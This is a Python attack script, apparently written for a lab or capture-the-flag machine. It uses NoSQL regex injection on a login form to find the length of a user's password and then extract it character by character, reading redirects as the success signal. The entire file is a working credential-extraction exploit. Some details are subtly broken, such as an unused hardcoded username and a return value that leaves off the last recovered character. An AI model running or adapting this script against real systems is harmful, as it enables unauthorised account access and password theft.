import requests
from urllib.parse import unquote_plus
import string

"""
This script only guesses passwords composed of uppercase letters (A–Z),
lowercase letters (a–z), and digits (0–9).
"""


# Guessing the password length of the given user in the given URL
def guess_password_length(url, user):
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    session = requests.Session()
    for i in range(1,100):
        data = [
            ("user", f"{user}"),
            ("pass[$regex]", rf"^.{{{i}}}$"),
            ("remember", "on")
        ]
        if i == 1:
            data_dict = dict(data)
            user = data_dict.get("user")
            print("-" * 40)
            print(f"Enumerating for {user}")
        # Prepare request before sending
        req = requests.Request("POST", url, data=data, headers=headers)
        prepped = session.prepare_request(req)
        # print("-" * 40)
        # print(f"Attempting {i}")
        # print("Decoded body:", unquote_plus(prepped.body))
        response = session.send(prepped, timeout=(5,10))
        if response.history:
            for r in response.history:
                location = r.headers.get("Location")
                if location == "/sekr3tPl4ce.php":
                    num = i + 1
                    print("-" * 40)
                    print(f"Number of characters in {user}'s password is {i}")
                    print("-" * 40)
                    # print("Exiting...")
                    return i
                # print("Redirected:", r.status_code, location)
    return None


# Define the ordinal based on the number 
def ordinal(num):
    # small helper function to turn 1 -> 1st, 2 -> 2nd, 3 -> 3rd, etc.
    if 10 <= num % 100 <= 20:
        suffix = "th"
    else:
        suffix = {1: "st", 2: "nd", 3: "rd"}.get(num % 10, "th")
    return f"{num}{suffix}"

# Guessing Characters of Password Characters for the above password length in num variable
def guess_password_char(num, user):
    password_char = []
    chars = list(string.digits + string.ascii_lowercase + string.ascii_uppercase)
    # print(chars)
    session = requests.Session()
    headers = {"Content-Type": "application/x-www-form-urlencoded"}

    base_data = [
        ("user", "john"),
        ("pass[$regex]", rf"^$"),
        ("remember", "on")
    ]

    # Looping through each nth position in the given password length
    for n in range(num, 0, -1):
        char_position = (num - n) + 1
        print(f"Trying position length n = {n}  →  Guessing {ordinal(char_position)} character")
        found_for_this_n = False
        # dots that remain after the candidate character for this iteration
        dots = '.' * (n - 1)
        # prefix is all characters found so far (empty on first iteration)
        prefix = "".join(password_char)
        print(f"Updated regex to {prefix}{dots}")


        # Guessing password character value inside each nth position
        for ch in chars:
            # Build the regex: prefix + candidate ch + remaining dots
            pattern = rf"^{prefix}{ch}{dots}$"
            new_data = [
                ("user", f"{user}"),
                ("pass[$regex]", pattern),
                ("remember", "on")
            ]
            # Prepare request before sending
            req = requests.Request("POST", url, data=new_data, headers=headers)
            prepped = session.prepare_request(req)
            # print("Decoded body:", unquote_plus(prepped.body))
            response = session.send(prepped, timeout=(5,10))
            if response.history:
                for r in response.history:
                    location = r.headers.get("Location")
                    if location == "/sekr3tPl4ce.php":
                        # print("Match found:", unquote_plus(prepped.body))
                        password_char.append(ch)
                        # print("Current discovered prefix:", "".join(password_char))
                        # print("Exiting...")
                        found_for_this_n = True
                        break
            if found_for_this_n:
                break
        # update pass_value
        pass_value = f"{prefix}{dots}"
        # Return pass_value after guessing every character in the password 
    return pass_value

# Main program starts from here
if __name__ == '__main__':
    target_ip = input("Enter Target IP: ") or "10.10.49.44"
    url = f"http://{target_ip}/login.php"
    user = input("Enter username: ") or "admin"
    num = guess_password_length(url, user)
    final_password = guess_password_char(num, user)
    print("-" * 40)
    print(f"{user}'s Password is: {final_password}")
    print("-" * 40)